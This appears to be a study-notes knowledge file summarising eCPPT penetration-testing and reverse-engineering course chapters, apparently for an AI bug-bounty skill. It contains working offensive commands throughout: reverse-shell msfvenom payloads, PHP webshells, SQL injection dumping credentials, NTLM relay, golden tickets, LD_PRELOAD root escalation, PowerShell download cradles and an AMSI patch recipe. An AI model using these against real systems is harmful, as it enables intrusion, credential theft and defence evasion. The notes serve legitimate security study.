# eCPPT v3 + Practical Reverse Engineering

> Paraphrased source notes distilled 2026-12-15 from https://3bdo-fathi.github.io (mirror: `knowledge/3bdo-fathi/`). Part of skill `bb-hunt-methodology`; the Floor (`SYSTEM-PROMPT.md §1`) outranks every line here, and `SKILL.md §4` lists the standing overrides. Each `## Bucket summary` ends with the **floor flags** for this file — those items are reference-only. Techniques are leads for hypotheses, never evidence; prove on-target and pass the 8-gate.

## eCPPT Part 1 - System Security & x86 Assembly Fundamentals
source: https://3bdo-fathi.github.io/posts/ecppt-v3-part-1-system-security-x86-assembly/  ·  file: knowledge/3bdo-fathi/ecppt-v3/ecppt-v3-part-1-system-security-x86-assembly.md
relevance: reference-only
### Topics (complete)
- CPU internals / fetch-decode-execute cycle: CU, ALU, register file, bus, RAM; EIP advances after execute
- IA-32 register file: EAX (accumulator/return value), EBX (base), ECX (counter), EDX (data, MUL/DIV high half), ESI/EDI (string src/dst), ESP/EBP/EIP, sub-registers AX/AH/AL etc.
- EFLAGS: ZF (JE/JZ), CF (unsigned overflow), SF (signed jumps), OF (signed overflow) and their exploit relevance (integer wrap)
- Process virtual memory (32-bit 4 GB): .text (R-X), .data, .bss (zero-filled), heap (grows up), stack (grows down), kernel space, NULL trap page
- Stack anatomy: args [ebp+8..], saved EIP [ebp+4], saved EBP [ebp], locals [ebp-N]
- Prologue/epilogue: push ebp; mov ebp,esp; sub esp,X / mov esp,ebp; pop ebp; ret (ret == pop eip)
- Calling conventions: cdecl (caller cleans, varargs ok), stdcall (callee `ret N`, Win32 API), fastcall (ECX/EDX first two args)
- Endianness: x86 little-endian; address 0x625011AF is written b"\xaf\x11\x50\x62"
- Debugger tooling: GDB+GEF/PEDA, x64dbg/x32dbg, Immunity+mona.py, WinDbg
- Attack-chain notes: feeds Part 2 (BOF) and Part 10 (AMSI patch needs calling-convention/opcode knowledge)
### Techniques, checks & commands
- Memory-corruption mental model: unbounded copy into [ebp-N] writes upward over saved EBP then saved EIP; `ret` then jumps to attacker value.
- Access violation code 0xC0000005 = user code touched kernel/unmapped page.
- GDB/GEF one-shots: `gdb -q ./vulnerable_elf`; `break main`; `run $(python3 -c "print('A'*100)")`; `info registers`; `x/16wx $esp`; `x/10i $eip`.
- AMSI patch concept: replace AmsiScanBuffer body with `mov eax,0x80070057; ret` (needs opcode/convention knowledge).
- Refs: Intel SDM, SysV i386 ABI, Aleph One "Smashing the Stack" (Phrack 49), OST2 Arch1001, GEF, OverTheWire narnia/protostar.
### Maps to
- none (binary exploitation background; no web card). Context for practical-reverse-engineering chapters below.

## eCPPT Part 2 - Exploit Development: Stack-Based & SEH Buffer Overflows
source: https://3bdo-fathi.github.io/posts/ecppt-v3-part-2-exploit-development-buffer-overflows/  ·  file: knowledge/3bdo-fathi/ecppt-v3/ecppt-v3-part-2-exploit-development-buffer-overflows.md
relevance: reference-only
### Topics (complete)
- Stack BOF mechanics (strcpy/strcat/gets/scanf unbounded, overwrite saved EIP)
- 6-step lifecycle: spike/fuzz -> exact offset -> verify EIP control -> bad chars -> JMP ESP gadget -> shellcode+NOP sled
- Step 1 network fuzzing: incremental-size socket loop (python3, TCP, TRUN-style command), crash = last size
- Step 2 offset: `msf-pattern_create -l 2400`; `msf-pattern_offset -q 386F4337 -l 2400` (example offset 2003)
- Step 3 verify: A*offset + B*4 + C*300 -> EIP==42424242, ESP -> C buffer
- Step 4 bad chars: \x00 \x0a \x0d; `!mona bytearray -b "\x00"`; send \x01-\xff; `!mona compare -f C:\mona\bytearray.bin -a <ESP>` until Status: Unmodified
- Step 5 gadget: static `JMP ESP` (\xff\xe4) in module with ASLR/SafeSEH/Rebase all off: `!mona jmp -r esp -cpb "\x00\x0a\x0d"`
- Step 6 shellcode: `msfvenom -p windows/shell_reverse_tcp LHOST=.. LPORT=4444 -b "\x00\x0a\x0d" -f python -v shellcode`; NOP sled \x90*32 for decoder
- SEH overflow: nSEH + handler on stack linked list; overwrite nSEH with `\xeb\x06\x90\x90`, handler with POP POP RET; exception -> handler -> pop,pop,ret lands at nSEH ([ESP+8]) -> short jump over handler into shellcode
- Mitigations/bypass table: DEP/NX -> ROP (VirtualProtect/VirtualAlloc); ASLR -> non-ASLR module or info leak; SafeSEH -> POP POP RET from non-SafeSEH module; /GS canary -> SEH overwrite (handler fires before canary check) or format-string leak
- Chain: Part 3 finds custom daemon -> Part 2 exploit -> Part 5 privesc -> Part 6 pivot
### Techniques, checks & commands
- Checklist: crash size -> pattern offset -> control EIP -> bad-char audit -> clean module (ASLR/SafeSEH/Rebase false) -> JMP ESP little-endian -> msfvenom with -b -> NOP pad -> listener.
- Signal: EIP == 42424242 and ESP at the C buffer means ready for gadget step.
- Practice: vulnserver (TRUN), TryHackMe Buffer Overflow Prep, Corelan tutorials, mona.py, Exploit-DB.
- Floor note: memory-corruption exploit dev against live targets is out of web-bounty scope; lab/reference only.
### Maps to
- none (no web card). Possible future `methodology/cards` candidate: memory-corruption/BOF reference (low priority for web BB).

## eCPPT Part 8 - Web Application Pentesting: OWASP WSTG & Critical Flaws
source: https://3bdo-fathi.github.io/posts/ecppt-v3-part-8-web-application-penetration-testing/  ·  file: knowledge/3bdo-fathi/ecppt-v3/ecppt-v3-part-8-web-application-penetration-testing.md
relevance: web-bb-support
### Topics (complete)
- OWASP WSTG v4.2 lifecycle: recon (subfinder/amass, wappalyzer/whatweb, ffuf/feroxbuster) -> vuln assessment (nikto, nuclei, Burp parameter mapping) -> input-validation exploitation (SQLi, LFI, upload, XSS) -> foothold
- SQL injection: union-based in-band, error-based, boolean/time blind
- Manual MySQL/MariaDB union workflow; sqlmap automation
- LFI: php://filter source disclosure, log poisoning to RCE
- File upload defense/evasion matrix; exiftool polyglots
- OS command injection evasion (separators, ${IFS}, quote/wildcard tricks)
- Attack-chain tie-ins: webshell as www-data -> Linux privesc (Part 5) -> pivot (Part 6) -> internal AD
- References: WSTG, ASVS, OWASP Top 10:2021, PortSwigger Academy, HackTricks, PayloadsAllTheThings, SecLists, ATT&CK T1190
### Techniques, checks & commands
- UNION SQLi: column count via `id=1' ORDER BY 5-- -` (error "Unknown column '5'" => 4 cols); find reflected columns with `id=-1' UNION SELECT 1,2,3,4-- -` (negative id to blank the original row); then:
  - `' UNION SELECT 1, database(), version(), user()-- -`
  - `' UNION SELECT 1, group_concat(table_name),3,4 FROM information_schema.tables WHERE table_schema=database()-- -`
  - `' UNION SELECT 1, group_concat(column_name),3,4 FROM information_schema.columns WHERE table_name='users'-- -`
  - `' UNION SELECT 1, group_concat(username,0x3a,password),3,4 FROM users-- -`
  - Floor: one record proves access; do not dump user tables.
- Blind: boolean (true/false page diff) and time (`SLEEP()` MySQL, `WAITFOR DELAY` MSSQL).
- sqlmap: `sqlmap -u URL --batch --random-agent --level=5 --risk=3 --dbs`; `-D db -T users --dump`; `--os-shell` (needs FILE + stacked queries). Bounty floor: no --dump of real data, no --os-shell.
- LFI w/ appended extension: `?page=php://filter/convert.base64-encode/resource=config` then base64-decode for creds/tokens (report, never reuse).
- Log poisoning: put `<?php system($_GET['c']); ?>` in User-Agent via curl -H; include `/var/log/apache2/access.log` (also `/var/log/auth.log` via SSH username) with `&c=id`; signal `uid=33(www-data)`. Benign proof = `id`/marker only; no reverse shell.
- Upload evasion matrix: client-side JS check -> rename in Burp after validation; MIME check -> Content-Type image/jpeg|png; blacklist -> .phtml .php3 .php4 .php5 .phar .inc; case -> .pHp .PhP .pHP5; magic bytes -> prefix `GIF89a;` or polyglot.
  - `exiftool -Comment="<?php system(\$_GET['cmd']); ?>" legit_photo.jpg -o shell.php.jpg`
  - `echo -e 'GIF89a;\n<?php system($_GET["cmd"]); ?>' > shell.php`
- Command injection: separators `; && || |`; whitespace bypass `127.0.0.1;cat${IFS}/etc/passwd`; blacklist bypass quote-split `c'a't /et'c'/pas's'wd`; wildcard binary `/bin/n? ...`.
### Maps to
- methodology/cards/vuln/file-upload.md, methodology/cards/vuln/file-inclusion.md, methodology/cards/vuln/command-injection.md, methodology/cards/vuln/lfi2rce-via-php-filters.md; skills: sqli, file-inclusion, file-upload, command-injection, web-fuzzing

## eCPPT Part 9 - Client-Side Attacks: Weaponization & Phishing Delivery
source: https://3bdo-fathi.github.io/posts/ecppt-v3-part-9-client-side-attacks/  ·  file: knowledge/3bdo-fathi/ecppt-v3/ecppt-v3-part-9-client-side-attacks.md
relevance: reference-only
### Topics (complete)
- Inbound vs outbound vector: client-side relies on user-initiated outbound connections, skipping inbound firewall rules
- Pipeline: OSINT/pretext -> GoPhish + DNS auth -> weaponization (VBA macro, HTML smuggling) -> delivery -> MOTW bypass -> C2 beacon
- Social-engineering psychology (Cialdini): authority, urgency/scarcity, consistency, social proof
- Target OSINT: `theHarvester -d targetcompany.com -b linkedin,google -l 200`; `exiftool -Creator -Author -Producer -Company *.pdf` for usernames/OS from document metadata
- GoPhish campaign flow: sending profile, template, landing page, click telemetry, credential capture + redirect
- Email auth records: SPF `v=spf1 ip4:... ~all`, DKIM keypair signing, DMARC `p=reject` (RFC 7208/6376/7489)
- VBA macros: AutoOpen / Document_Open / Workbook_Open; WScript.Shell Run of hidden `powershell -NoP -NonI -W Hidden -Enc`; MacroPack obfuscation (`macro_pack.exe --obfuscate -t MSWORD -G document.docm`)
- HTA attacks: mshta.exe runs outside browser sandbox; Window_OnLoad VBScript; remote `mshta.exe http://host/payload.hta`
- HTML smuggling: JS builds Blob from base64 array, createObjectURL, synthetic a.click() download; gateways only see benign HTML/JS
- MOTW (Zone.Identifier=3 ADS) bypass: ISO/VHD containers strip the flag from inner files; disguised .lnk inside
- Chain: smuggled container -> C2 beacon (Part 7) -> AMSI bypass (Part 10) -> AD (Part 4); ATT&CK T1566.001/.002, T1204.002, T1027.006
### Techniques, checks & commands
- Defender-side/observable notes useful for web BB only tangentially: sites serving data via Blob + a[download] with base64 arrays are the HTML-smuggling shape; Content-Disposition/download-attribute flows are the web-side primitive.
- Everything else is malware delivery / real-person phishing: reference only.
### Maps to
- none (floor flags below). Slight overlap: skills `content-spoofing`, `dangling-markup` only conceptually.

## eCPPT Part 3 - Network Penetration Testing: Discovery, Enumeration & Network Attacks
source: https://3bdo-fathi.github.io/posts/ecppt-v3-part-3-network-penetration-testing/  ·  file: knowledge/3bdo-fathi/ecppt-v3/ecppt-v3-part-3-network-penetration-testing.md
relevance: infra-internal
### Topics (complete)
- Multi-layer host discovery: ARP sweep on local L2, combined ICMP/TCP SYN/TCP ACK/UDP probes when routed
- Nmap wire mechanics: -sT vs -sS (half-open RST), -sU, Null/Fin/Xmas scan behaviour
- Two-phase scanning methodology (fast all-port then targeted -sC -sV -O)
- Deep protocol enumeration: SNMP, DNS AXFR, SMB/RPC
- MITM: LLMNR / NBT-NS poisoning with Responder; SMB relay with ntlmrelayx (needs SMB signing disabled)
- Defence/firewall evasion: fragmentation, decoys, source-port spoofing
- Chain links to Part 4 (AD), Part 6 (lateral), Part 8 (web ports found)
### Techniques, checks & commands
- Discovery checklist:
  - Local: `sudo nmap -sn -PR 192.168.1.0/24`
  - Routed: `sudo nmap -sn -PE -PP -PS22,80,443,445 -PA80,3389 -PU53 10.10.10.0/24 -oA discovery_sweep` (also -PM mask, -PU40125)
- Scan checklist: `sudo nmap -p- --min-rate 2500 -T4 HOST -oN open_ports.txt`; extract `PORTS=$(grep '^[0-9]' open_ports.txt | cut -d/ -f1 | tr '\n' ',' | sed 's/,$//')`; then `sudo nmap -p $PORTS -sC -sV -O HOST -oA targeted_service_audit`.
- Scan semantics: -sS needs root, no app-layer log; -sT unprivileged, logged; -sU no reply = open|filtered, ICMP unreachable = closed, very slow, needed for DNS/SNMP/TFTP; -sN/-sF/-sX closed=RST, open=drop (useless against modern Windows).
- SNMP (UDP 161): `onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt HOST`; `snmpwalk -v2c -c public HOST`; `... hrSWRunName` (processes); OID `1.3.6.1.4.1.77.1.2.25` (Windows user accounts).
- DNS: `dig axfr @NS domain` (zone transfer leaks internal naming).
- SMB/RPC: `enum4linux-ng -A HOST -oA report`; `crackmapexec smb HOST --shares`; `crackmapexec smb CIDR --gen-relay-list targets_without_signing.txt`.
- LLMNR/NBT-NS: client mistypes \\filesrev -> DNS fails -> broadcast -> attacker answers -> NetNTLMv2 sent. `sudo responder -I eth0 -dwv`; crack `hashcat -m 5600 hashes.txt rockyou.txt -O`.
- Relay: set SMB=Off, HTTP=Off in /etc/responder/Responder.conf; `sudo ntlmrelayx.py -tf targets_without_signing.txt -smb2support -socks`; then `proxychains secretsdump.py DOMAIN/VICTIM@HOST`. Relay fails when signing is enforced.
- Evasion flags: `-f --mtu 16`; `-D decoy1,decoy2,ME,decoy3`; `-g 53` (source-port trust of DNS/HTTP).
- Floor: poisoning/relay hits real users on a shared segment; internal-network only, not web BB.
### Maps to
- none (internal network). Loose link: `ntlm-info`, `tech-infra-appliances` skills.

## eCPPT Part 4 - Active Directory Pentesting: Kerberos, Domain Attacks & Persistence
source: https://3bdo-fathi.github.io/posts/ecppt-v3-part-4-active-directory-penetration-testing/  ·  file: knowledge/3bdo-fathi/ecppt-v3/ecppt-v3-part-4-active-directory-penetration-testing.md
relevance: infra-internal
### Topics (complete)
- AD architecture: forest, domain, OUs/GPOs, trusts (one-way, two-way, transitive, external, forest)
- Domain enumeration with PowerView; BloodHound/SharpHound attack-path graphs
- Kerberos 5-step flow: AS-REQ/AS-REP (TGT, krbtgt-encrypted), TGS-REQ/TGS-REP (service-account-key encrypted), AP-REQ
- Kerberoasting; AS-REP roasting (DONT_REQ_PREAUTH)
- Credential replay: Pass-the-Hash, Pass-the-Ticket (.kirbi / .ccache)
- Persistence: DCSync, Golden Ticket (forged TGT w/ krbtgt hash), Silver Ticket (forged TGS w/ service hash, never touches DC)
- Chain: Part 3 creds -> BloodHound/Kerberoast -> DCSync -> golden ticket -> C2 persistence
### Techniques, checks & commands
- PowerView: `Import-Module .\PowerView.ps1`; `Get-Domain`; `Get-DomainPolicy`; `Get-DomainUser -Properties samaccountname,description` (passwords in descriptions); `Get-DomainGroupMember -Identity "Domain Admins"`; `Find-LocalAdminAccess`.
- BloodHound: `Invoke-BloodHound -CollectionMethods All -OutputDirectory C:\Temp -ZipFileName ad_loot.zip`; queries: Shortest Paths to Domain Admins / from Kerberoastable Users / to High Value Targets.
- Kerberoast: `.\Rubeus.exe kerberoast /outfile:kerb_hashes.txt /format:hashcat` or `GetUserSPNs.py DOMAIN/user:pass -dc-ip IP -request -outputfile f`; crack `hashcat -m 13100`.
- AS-REP roast: `GetNPUsers.py DOMAIN/ -usersfile users.txt -format hashcat -outputfile f -dc-ip IP`; crack `hashcat -m 18200`.
- PtH: `wmiexec.py -hashes :NTHASH Administrator@IP`; `crackmapexec smb CIDR -u Administrator -H NTHASH --exec-method smbexec -x "whoami"`.
- PtT: `.\Rubeus.exe dump`; `.\Rubeus.exe ptt /ticket:<b64 kirbi>`; verify `klist`, `dir \\DC01.dom\c$`.
- DCSync: `secretsdump.py DOMAIN/da_user:pass@DC -just-dc-user krbtgt` (needs DS-Replication-Get-Changes-All).
- Golden ticket: `mimikatz # kerberos::golden /user:Administrator /domain:D /sid:S-1-5-21-... /krbtgt:HASH /id:500 /ptt`.
- Detection angle: golden = anomalous TGT lifetimes in KDC logs; silver = invisible to DC logs.
- Floor: credential theft/forging against real domain; reference-only for web BB.
### Maps to
- none (AD). Skills adjacent: `cloud-and-ad`, `m365-entra-attack`, `ntlm-info`.

## eCPPT Part 5 - Windows & Linux Privilege Escalation Playbook
source: https://3bdo-fathi.github.io/posts/ecppt-v3-part-5-privilege-escalation-playbook/  ·  file: knowledge/3bdo-fathi/ecppt-v3/ecppt-v3-part-5-privilege-escalation-playbook.md
relevance: infra-internal
### Topics (complete)
- Windows: token impersonation (SeImpersonatePrivilege) / Potato family
- Windows: unquoted service paths; modifiable service binaries/weak DACLs
- Windows: AlwaysInstallElevated MSI
- Windows: silent UAC bypass (fodhelper/sdclt auto-elevate registry hijack)
- Linux: automated enum (LinPEAS/LinEnum); sudo -l / GTFOBins
- Linux: SUID audit + PATH hijack on relative calls
- Linux: sudo env_keep+=LD_PRELOAD
- Linux: capabilities (cap_setuid+ep)
- Linux: writable /etc/passwd
- Chain: webshell as www-data (Part 8) -> root -> LSASS/pivot (Parts 4, 6)
### Techniques, checks & commands
- Windows checklist:
  - `whoami /priv` for SeImpersonatePrivilege (service accounts, IIS APPPOOL); tools: `PrintSpoofer.exe -i -c cmd.exe` (Win10/2016/2019), `JuicyPotato.exe -l 1337 -p c:\temp\shell.exe -t * -c {CLSID}` (2008/2012), `GodPotato-NET4.exe -cmd "cmd.exe /c whoami"` (10/11/2022).
  - Unquoted path: `wmic service get name,displayname,pathname,startmode | findstr /i /v "c:\windows\\" | findstr /i /v """`; need write on a path component (e.g. C:\Program Files\Development.exe); then `net stop/start`.
  - Weak DACL: `accesschk.exe /accepteula -ucwv users Svc`; `sc config Svc binpath= "..."`; `sc stop/start`.
  - AlwaysInstallElevated: `reg query HKCU|HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` (both 0x1); `msfvenom -p windows/shell_reverse_tcp LHOST= LPORT= -f msi -o install.msi`; `msiexec /quiet /qn /i install.msi`.
  - UAC: `reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "<cmd>" /f` + `/v DelegateExecute /f`, run `fodhelper.exe`.
- Linux checklist:
  - `find / -perm -u=s -type f 2>/dev/null`; `strings` the custom SUID for non-absolute calls; fake `/tmp/service` script (`/bin/bash -p`), `export PATH=/tmp:$PATH`.
  - `sudo -l`: NOPASSWD binaries -> GTFOBins (`sudo find . -exec /bin/sh \; -quit`); env_keep+=LD_PRELOAD -> evil.c with `_init(){unsetenv("LD_PRELOAD");setgid(0);setuid(0);system("/bin/bash");}`; `gcc -fPIC -shared -o /tmp/evil.so evil.c -nostartfiles`; `sudo LD_PRELOAD=/tmp/evil.so /usr/bin/find`.
  - `getcap -r / 2>/dev/null`; cap_setuid+ep on python -> `os.setuid(0)`.
  - Writable /etc/passwd: `openssl passwd -1 -salt rootpw Password123`, append `user:HASH:0:0:root:/root:/bin/bash`, `su`.
- Floor: post-exploitation on a host; bounty rules stop at proof of RCE. Reference-only.
### Maps to
- none (privesc). Web tie-in: after command-injection/webshell, a benign `id` is the stop point (cards/vuln/command-injection.md).

## eCPPT Part 6 - Lateral Movement, Pivoting & Network Port Forwarding
source: https://3bdo-fathi.github.io/posts/ecppt-v3-part-6-lateral-movement-and-pivoting/  ·  file: knowledge/3bdo-fathi/ecppt-v3/ecppt-v3-part-6-lateral-movement-and-pivoting.md
relevance: infra-internal
### Topics (complete)
- Dual-homed pivot concept; multi-tier topology (DMZ -> internal -> DB enclave, double pivot)
- SSH forwarding trifecta: -L local, -R remote, -D dynamic SOCKS; proxychains
- Ligolo-ng layer-3 TUN pivoting vs layer-7 SOCKS limitations
- Chisel reverse SOCKS over HTTP/WebSocket
- Windows lateral movement: Evil-WinRM, WMIExec, PsExec, RDP pass-the-hash (Restricted Admin)
- Chain links to Parts 4, 5, 7, 2
### Techniques, checks & commands
- SSH: `ssh -N -f -L 3306:172.16.1.50:3306 user@PIVOT` then `mysql -h 127.0.0.1 -P 3306`; `ssh -N -f -R 4444:ATTACKER:4444 attacker@ATTACKER`; `ssh -N -f -D 9050 user@PIVOT`; proxychains4.conf `socks5 127.0.0.1 9050` + `proxy_dns`; `proxychains nmap -sT -Pn -p 22,80,445 IP` (SYN/ICMP scans do not work through SOCKS).
- Ligolo-ng: `sudo ip tuntap add user $(whoami) mode tun ligolo; sudo ip link set ligolo up`; `./proxy -selfcert -laddr 0.0.0.0:11601`; target `./agent -connect ATTACKER:11601 -ignore-cert` (agent.exe on Windows); in proxy shell `session` then `start`; `sudo ip route add 172.16.1.0/24 dev ligolo`.
- Chisel: `chisel server --reverse --port 8000`; target `chisel client ATTACKER:8000 R:1080:socks` -> SOCKS5 on kali 127.0.0.1:1080 (egress limited to 80/443).
- Windows lateral: `evil-winrm -i IP -u Administrator -H NTHASH` (5985/5986); `wmiexec.py -hashes :H Administrator@IP "whoami && ipconfig"` (Win32_Process.Create over DCOM, no service); `psexec.py -hashes :H Administrator@IP` (PSEXESVC service, SYSTEM); `xfreerdp /v:IP /u:Administrator /pth:H /cert:ignore`.
- SSRF-to-internal parallel for web BB: internal DB/DC addresses are the "targets behind pivot"; web analogue is SSRF reach, but proofs stay at outbound/reachability only.
- Floor: lateral movement/pivoting into a client network is outside web-BB scope (no lateral movement per Floor SSRF rule). Reference-only.
### Maps to
- none. Loosely: skill `ssrf` (internal reachability concept), cards/vuln/ssrf-server-side-request-forgery.md for the web equivalent.

## eCPPT Part 7 - Command and Control (C2): Architecture, Frameworks & Infrastructure
source: https://3bdo-fathi.github.io/posts/ecppt-v3-part-7-command-and-control-c2/  ·  file: knowledge/3bdo-fathi/ecppt-v3/ecppt-v3-part-7-command-and-control-c2.md
relevance: reference-only
### Topics (complete)
- C2 taxonomy: listener, stager (staged/stageless), agent/implant
- Multi-tier redirector infrastructure (disposable edge, hidden team server on WireGuard)
- Apache mod_rewrite redirector filtering (UA + URI match, else 302 to benign site)
- Beacon timing and jitter
- Domain fronting (SNI vs Host header split over CDN)
- Framework matrix: PowerShell-Empire, Sliver, Mythic, Havoc, Metasploit
- Empire/Starkiller operations: server+client, HTTP listener, multi/launcher stager, agent interaction, PowerUp/Mimikatz modules
- Blue-team detection: JA3/JA3S TLS fingerprints, beacon periodicity/IAT analysis, DNS entropy/frequency
- Malleable profiles (traffic mimicry of O365/GA)
### Techniques, checks & commands
- Redirector rule shape: `RewriteCond %{HTTP_USER_AGENT} ^Mozilla/5.0 ...$` + `RewriteRule ^/api/v1/telemetry$ http://TEAMSERVER:8080%{REQUEST_URI} [P]`, catch-all `RewriteRule ^.*$ https://www.microsoft.com/ [R=302,L]`.
- Domain fronting: TLS SNI = reputable domain on same CDN, inner `Host: attacker-c2.workers.dev`; CDN routes on Host (largely blocked by CDNs today).
- Empire: `sudo powershell-empire server`; `powershell-empire client` (Starkiller web UI port 1337); `uselistener http` set Name/Host/Port/DefaultDelay 5/DefaultJitter 0.3; `usestager multi/launcher` set Listener/Language; agent: `interact`, `sysinfo`, `sleep 5 0.3`, `usemodule powershell/privesc/powerup/allchecks`, `usemodule powershell/credentials/mimikatz/logonpasswords`.
- Detection ideas (defender view): JA3 hash allow/deny, jitter statistics, high-entropy TXT/A subdomain queries.
- Web-BB relevance: the hunt-side OSINT value is that exposed team servers/redirectors show anomalous 302-to-benign behaviour for non-matching UA/URI; not an in-scope activity.
### Maps to
- none (floor flags below).

## eCPPT Part 10 - PowerShell for Pentesters: Offensive Ops & AMSI Evasion
source: https://3bdo-fathi.github.io/posts/ecppt-v3-part-10-powershell-for-pentesters/  ·  file: knowledge/3bdo-fathi/ecppt-v3/ecppt-v3-part-10-powershell-for-pentesters.md
relevance: reference-only
### Topics (complete)
- Living-off-the-land PowerShell; typed-object pipeline
- Execution policy and WMI/CIM enumeration
- In-memory download cradles (IEX + WebClient / Invoke-WebRequest / proxy-aware)
- PowerSploit ecosystem: PowerView, PowerUp, code execution (Invoke-Shellcode, ReflectivePEInjection, DllInjection), exfiltration (Invoke-Mimikatz, NinjaCopy)
- AMSI architecture: amsi.dll in-process, AmsiScanBuffer -> RPC -> Defender (RESULT_DETECTED 32768 / CLEAN 0)
- AMSI memory patching via VirtualProtect (x64 `B8 57 00 07 80 C3` = mov eax,0x80070057; ret)
- AST obfuscation (Invoke-Obfuscation) vs Script Block Logging EID 4104
- Chain to Parts 4, 5, 7, 9
### Techniques, checks & commands
- Enumeration: `Get-ExecutionPolicy`; `powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden`; `Get-CimInstance Win32_OperatingSystem | Select Caption,Version,OSArchitecture`; `Get-CimInstance Win32_UserAccount`.
- Cradles: `IEX (New-Object Net.WebClient).DownloadString('http://HOST:8000/PowerUp.ps1')`; `IEX (Invoke-WebRequest -Uri URL -UseBasicParsing).Content`; proxy-aware variant with `$wc.Proxy.Credentials = [CredentialCache]::DefaultNetworkCredentials`.
- PowerView/PowerUp: `Get-NetGroupMember -GroupName "Domain Admins"`, `Find-LocalAdminAccess -Verbose`, `Invoke-AllChecks`, `Write-ServiceExec`, `Invoke-Shellcode -ProcessID`, `Invoke-Mimikatz -DumpCreds`.
- AMSI patch recipe: Add-Type P/Invoke (LoadLibrary, GetProcAddress, VirtualProtect), resolve AmsiScanBuffer, set 0x40, Marshal.Copy 6-byte patch, restore protection.
- Obfuscation patterns: backtick insertion, `$env:ComSpec[4,15,25]` slicing, reversed-string join to build `Invoke-Test`.
- Floor: defence-evasion + credential dumping tooling; reference-only. Not staged.
### Maps to
- none (floor flags below).

## Practical Reverse Engineering Ch.1 - x86 and x64 Architecture
source: https://3bdo-fathi.github.io/posts/practical-reverse-engineering-chapter-1/  ·  file: knowledge/3bdo-fathi/practical-reverse-engineering/practical-reverse-engineering-chapter-1.md
relevance: reference-only
### Topics (complete)
- Execution modes: real (16-bit), protected (32-bit), long (64-bit); 64-bit doubles GPRs to 16, drops segmentation, RIP-relative default
- Privilege rings 0-3 (Windows/Linux use 0 and 3); CPL in %cs bits 0:1, DPL in descriptors, RPL in selectors
- Register tables x86 vs x64 (RAX..R15 and sub-registers; 32-bit writes zero upper half, 16/8-bit do not)
- RIP-relative addressing; RFLAGS bits (CF0, ZF6, SF7, DF10, OF11), CLD/STD
- Control/system registers: CR0 (PE, WP bit16), CR2 (fault addr), CR3 (PDBR), CR4 (PAE, SMEP, SMAP), DR0-DR7 hardware breakpoints
- Prologue/epilogue, LEAVE
- Instruction semantics: MOV vs LEA, string ops with REP (rep stosd = memset, repne scasb = strlen)
- Strength reduction: division by constant via magic multiply + shift (0x55555556 for /3; D ≈ 2^(32+S)/M)
- Stack layout and calling-convention table (cdecl/stdcall/fastcall/x64 Windows/System V) incl. MSVC name mangling (_f, _f@N, @f@N)
- Windows x64 convention: RCX/RDX/R8/R9, 32-byte shadow space, 16-byte RSP alignment before CALL
- Control flow: conditional jump mapping (JE/JNE/JA/JB/JG/JL); switch lowering (if-else cascade, binary search, jump table with bounds check)
- Virtual memory: 32-bit 10/10/12 paging, PAE (64 GB, NX bit 63), x64 4-level (PML4/PDPT/PD/PT)
- Walk-through: Sample J DllMain (anti-VM SIDT/Red Pill check -> toolhelp enumeration -> find explorer.exe -> OpenProcess/VirtualAllocEx/WriteProcessMemory/CreateRemoteThread)
- Exercises: FPO (ESP- vs EBP-relative addressing); why SIDT anti-VM is obsolete (multi-core per-CPU IDTR, KVA shadow, VT-x trapping); popcnt bit-twiddling recognition (0x55555555/0x33333333/0x0F0F0F0F/imul 0x01010101/shr 24)
- Cheat-sheet: telescope $rsp, ROPgadget/rp++, vmmap/checksec, trace; references Ghidra, GEF, x64dbg, crackmes.one
### Techniques, checks & commands
- RE recognition patterns: `rep stosd` after xor eax,eax = memset 0; `repne scasb` + `not ecx; dec ecx` = strlen; imul by odd magic constant + shr 31 fix-up = signed divide by constant; `sub reg,lo; cmp reg,n; ja default; jmp [table+reg*4]` = dense switch; popcount constants as above.
- Injection API sequence to flag in samples: CreateToolhelp32Snapshot -> Process32FirstW/NextW -> _wcsicmp "explorer.exe" -> OpenProcess(0x1F0FFF) -> VirtualAllocEx(PAGE_EXECUTE_READWRITE 0x40) -> WriteProcessMemory -> CreateRemoteThread.
- Anti-VM: SIDT idt base high byte >= 0xD0 means VM (legacy only).
- Audit commands: `checksec`, `vmmap` for NX/ASLR/PIE/RWX segments; `ROPgadget --binary target`; `rp++ -f target.exe -r 5`.
- Floor: Sample J is process-injection malware behaviour; study only.
### Maps to
- none (RE background; no web card).

## Practical Reverse Engineering Ch.2 - ARM Architecture and Assembly
source: https://3bdo-fathi.github.io/posts/practical-reverse-engineering-chapter-2/  ·  file: knowledge/3bdo-fathi/practical-reverse-engineering/practical-reverse-engineering-chapter-2.md
relevance: mobile
### Topics (complete)
- RISC load-store model (LDR/ADD/STR vs x86 memory-operand add)
- ARMv7-A modes: USR, SYS, SVC, IRQ, FIQ, ABT, UND, MON(TrustZone); banked SP/LR/SPSR (FIQ also R8-R12)
- Register roles (AAPCS): R0-R3 args/return, R4-R11 callee-saved, R11 FP, R12 IP, R13 SP, R14 LR, R15 PC (PC+8 ARM, PC+4 Thumb)
- CPSR/APSR flags N Z C V, T bit5, mode bits
- Barrel shifter (LSL/LSR/ASR/ROR/RRX) free on operand2; array indexing `LDR R0,[R1,R2,LSL #2]`
- ARM vs Thumb vs Thumb-2; interworking via LSB of BX/BLX target
- Addressing modes: offset, pre-index `!`, post-index; LDM/STM suffixes IA/IB/DA/DB; PUSH/POP equivalence
- 32-bit constants: literal pool `LDR R0,=imm` vs MOVW/MOVT
- Conditional execution (MOVEQ/MOVNE) and Thumb-2 IT blocks (ITTE, ITEE)
- Coprocessors: CP10/11 VFP/NEON, CP15 system control (MRC/MCR; TPIDRURW TLS read `MRC p15,0,R0,c13,c0,2`; I-cache invalidate `MCR p15,0,R0,c7,c5,0`)
- Walk-through: unk_function (Thumb-2 packet dispatcher: arg validation, state==2, magic 0x5953 'SY', command id <=4, dispatch table at dev+0x14, BLX handler) with structure recovery (DEVICE_CONTEXT, PACKET_HEADER) and idiomatic C
- Exercises: decode `ADD R0,R1,R2,ROR #16`, `RSB R0,R1,#0` (negate), `BIC R0,R1,R2,ASR #4`; ITEE recovery to if/else; self-modifying code needs D-cache clean + I-cache invalidate + ISB (`__clear_cache`)
